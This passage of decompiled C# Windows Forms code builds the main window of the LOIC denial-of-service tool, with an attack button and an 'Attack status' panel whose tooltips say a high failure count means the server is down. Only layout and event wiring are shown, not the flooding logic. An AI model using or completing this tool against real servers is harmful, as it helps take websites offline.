		((Control)cmdAttack).BackColor = Color.FromArgb(32, 64, 96);
		((Control)cmdAttack).Font = new Font("Arial", 12f, (FontStyle)0, (GraphicsUnit)3, (byte)0);
		((Control)cmdAttack).ForeColor = Color.Azure;
		((Control)cmdAttack).Location = new Point(6, 19);
		((Control)cmdAttack).Name = "cmdAttack";
		((Control)cmdAttack).Size = new Size(246, 50);
		((Control)cmdAttack).TabIndex = 1;
		((Control)cmdAttack).Text = "IMMA CHARGIN MAH LAZER";
		TTip.SetToolTip((Control)(object)cmdAttack, "I sincerely hope you can guess what this button does.");
		((ButtonBase)cmdAttack).UseVisualStyleBackColor = false;
		((Control)cmdAttack).Click += cmdAttack_Click;
		((Control)label11).Location = new Point(212, 380);
		((Control)label11).Name = "label11";
		((Control)label11).Size = new Size(23, 23);
		((Control)label11).TabIndex = 10;
		((Control)groupBox5).Controls.Add((Control)(object)label19);
		((Control)groupBox5).Controls.Add((Control)(object)lbFailed);
		((Control)groupBox5).Controls.Add((Control)(object)lbRequested);
		((Control)groupBox5).Controls.Add((Control)(object)label22);
		((Control)groupBox5).Controls.Add((Control)(object)label23);
		((Control)groupBox5).Controls.Add((Control)(object)lbDownloaded);
		((Control)groupBox5).Controls.Add((Control)(object)lbDownloading);
		((Control)groupBox5).Controls.Add((Control)(object)lbRequesting);
		((Control)groupBox5).Controls.Add((Control)(object)lbConnecting);
		((Control)groupBox5).Controls.Add((Control)(object)lbIdle);
		((Control)groupBox5).Controls.Add((Control)(object)label12);
		((Control)groupBox5).Controls.Add((Control)(object)label13);
		((Control)groupBox5).Controls.Add((Control)(object)label14);
		((Control)groupBox5).Controls.Add((Control)(object)label15);
		((Control)groupBox5).Controls.Add((Control)(object)label16);
		((Control)groupBox5).ForeColor = Color.LightBlue;
		((Control)groupBox5).Location = new Point(212, 406);
		((Control)groupBox5).Name = "groupBox5";
		((Control)groupBox5).Size = new Size(758, 68);
		((Control)groupBox5).TabIndex = 5;
		groupBox5.TabStop = false;
		((Control)groupBox5).Text = "Attack status";
		((Control)label19).BackColor = Color.Azure;
		((Control)label19).Location = new Point(6, 40);
		((Control)label19).Name = "label19";
		((Control)label19).Size = new Size(746, 1);
		((Control)label19).TabIndex = 25;
		((Control)label19).Text = "Idle";
		label19.TextAlign = (ContentAlignment)32;
		((Control)lbFailed).Location = new Point(648, 41);
		((Control)lbFailed).Name = "lbFailed";
		((Control)lbFailed).Size = new Size(101, 24);
		((Control)lbFailed).TabIndex = 24;
		lbFailed.TextAlign = (ContentAlignment)32;
		TTip.SetToolTip((Control)(object)lbFailed, "How many times (in total) the webserver didn't respond. High number = server down.");
		((Control)lbRequested).Location = new Point(541, 41);
		((Control)lbRequested).Name = "lbRequested";
		((Control)lbRequested).Size = new Size(101, 24);
		((Control)lbRequested).TabIndex = 23;
		lbRequested.TextAlign = (ContentAlignment)32;
		TTip.SetToolTip((Control)(object)lbRequested, "How many times (in total) a download has been requested");
		((Control)label22).Location = new Point(648, 16);
		((Control)label22).Name = "label22";
		((Control)label22).Size = new Size(101, 24);
		((Control)label22).TabIndex = 22;
		((Control)label22).Text = "Failed";
		label22.TextAlign = (ContentAlignment)32;
		((Control)label23).Location = new Point(541, 16);
		((Control)label23).Name = "label23";
		((Control)label23).Size = new Size(101, 24);
		((Control)label23).TabIndex = 21;
		((Control)label23).Text = "Requested";
		label23.TextAlign = (ContentAlignment)32;
		((Control)lbDownloaded).Location = new Point(434, 41);
		((Control)lbDownloaded).Name = "lbDownloaded";
		((Control)lbDownloaded).Size = new Size(101, 24);
		((Control)lbDownloaded).TabIndex = 20;
		lbDownloaded.TextAlign = (ContentAlignment)32;
		TTip.SetToolTip((Control)(object)lbDownloaded, "How many times (in total) that a download has been initiated");
		((Control)lbDownloading).BackColor = Color.FromArgb(12, 24, 32);
		((Control)lbDownloading).Location = new Point(327, 41);
		((Control)lbDownloading).Name = "lbDownloading";
		((Control)lbDownloading).Size = new Size(101, 24);
		((Control)lbDownloading).TabIndex = 19;
		lbDownloading.TextAlign = (ContentAlignment)32;
		TTip.SetToolTip((Control)(object)lbDownloading, "How many threads that are downloading information from the server");
		((Control)lbRequesting).Location = new Point(220, 41);
		((Control)lbRequesting).Name = "lbRequesting";
		((Control)lbRequesting).Size = new Size(101, 24);
		((Control)lbRequesting).TabIndex = 18;
		lbRequesting.TextAlign = (ContentAlignment)32;
		TTip.SetToolTip((Control)(object)lbRequesting, "How many threads that are requesting information from the server");
		((Control)lbConnecting).Location = new Point(113, 41);
		((Control)lbConnecting).Name = "lbConnecting";
		((Control)lbConnecting).Size = new Size(101, 24);
		((Control)lbConnecting).TabIndex = 17;
		lbConnecting.TextAlign = (ContentAlignment)32;
		TTip.SetToolTip((Control)(object)lbConnecting, "How many threads that are trying to connect");
		((Control)lbIdle).Location = new Point(6, 41);
		((Control)lbIdle).Name = "lbIdle";
		((Control)lbIdle).Size = new Size(101, 24);
		((Control)lbIdle).TabIndex = 16;
		lbIdle.TextAlign = (ContentAlignment)32;
		TTip.SetToolTip((Control)(object)lbIdle, "How many threads that are without work. Should be 0");
		((Control)label12).Location = new Point(434, 16);
		((Control)label12).Name = "label12";
		((Control)label12).Size = new Size(101, 24);
		((Control)label12).TabIndex = 15;
		((Control)label12).Text = "Downloaded";
		label12.TextAlign = (ContentAlignment)32;
		((Control)label13).Location = new Point(327, 16);
		((Control)label13).Name = "label13";
		((Control)label13).Size = new Size(101, 24);
		((Control)label13).TabIndex = 14;
		((Control)label13).Text = "Downloading";
		label13.TextAlign = (ContentAlignment)32;
		((Control)label14).Location = new Point(220, 16);
		((Control)label14).Name = "label14";
		((Control)label14).Size = new Size(101, 24);
		((Control)label14).TabIndex = 13;
		((Control)label14).Text = "Requesting";
		label14.TextAlign = (ContentAlignment)32;
		((Control)label15).Location = new Point(113, 16);
		((Control)label15).Name = "label15";
		((Control)label15).Size = new Size(101, 24);
		((Control)label15).TabIndex = 12;
		((Control)label15).Text = "Connecting";
		label15.TextAlign = (ContentAlignment)32;
		((Control)label16).Location = new Point(6, 16);
		((Control)label16).Name = "label16";
		((Control)label16).Size = new Size(101, 24);
		((Control)label16).TabIndex = 11;
		((Control)label16).Text = "Idle";
		label16.TextAlign = (ContentAlignment)32;
		tShowStats.Interval = 10;
		tShowStats.Tick += tShowStats_Tick;
		pBanner.Image = (Image)(object)Resources.LOIC;
		((Control)pBanner).Location = new Point(12, 12);
		((Control)pBanner).Name = "pBanner";
		((Control)pBanner).Size = new Size(184, 462);
		pBanner.TabIndex = 12;
		pBanner.TabStop = false;
		cBrowser.IsWebBrowserContextMenuEnabled = false;
		((Control)cBrowser).Location = new Point(12, 12);
		((Control)cBrowser).MinimumSize = new Size(20, 20);
		((Control)cBrowser).Name = "cBrowser";
		cBrowser.ScriptErrorsSuppressed = true;
		cBrowser.ScrollBarsEnabled = false;
		((Control)cBrowser).Size = new Size(178, 459);
		((Control)cBrowser).TabIndex = 13;
		((Control)cBrowser).Visible = false;
		cBrowser.WebBrowserShortcutsEnabled = false;
		cBrowser.DocumentCompleted += cBrowser_DocumentCompleted;
		((ContainerControl)this).AutoScaleDimensions = new SizeF(6f, 14f);
		((ContainerControl)this).AutoScaleMode = (AutoScaleMode)1;
		((Control)this).BackColor = Color.FromArgb(12, 24, 32);
		((Form)this).ClientSize = new Size(982, 486);
		((Control)this).Controls.Add((Control)(object)cBrowser);
		((Control)this).Controls.Add((Control)(object)pBanner);
		((Control)this).Controls.Add((Control)(object)groupBox3);
		((Control)this).Controls.Add((Control)(object)groupBox5);
		((Control)this).Controls.Add((Control)(object)label11);
		((Control)this).Controls.Add((Control)(object)groupBox4);
		((Control)this).Controls.Add((Control)(object)label10);
		((Control)this).Controls.Add((Control)(object)label3);
		((Control)this).Controls.Add((Control)(object)label5);
		((Control)this).Controls.Add((Control)(object)groupBox2);
		((Control)this).Controls.Add((Control)(object)groupBox1);
		((Control)this).Font = new Font("Arial", 8.25f, (FontStyle)0, (GraphicsUnit)3, (byte)0);
		((Control)this).ForeColor = Color.LightBlue;
		((Form)this).MaximizeBox = false;
		((Control)this).Name = "frmMain";
		((Form)this).StartPosition = (FormStartPosition)1;
		((Control)this).Text = "frmMain";
		((Form)this).Load += frmMain_Load;
		((Control)groupBox1).ResumeLayout(false);
		((Control)groupBox1).PerformLayout();
		((Control)groupBox2).ResumeLayout(false);
		((Control)groupBox2).PerformLayout();
		((Control)groupBox3).ResumeLayout(false);
		((Control)groupBox3).PerformLayout();
		((ISupportInitialize)tbSpeed).EndInit();
		((Control)groupBox4).ResumeLayout(false);
		((Control)groupBox5).ResumeLayout(false);
		((ISupportInitialize)pBanner).EndInit();
		((Control)this).ResumeLayout(false);
	}
}
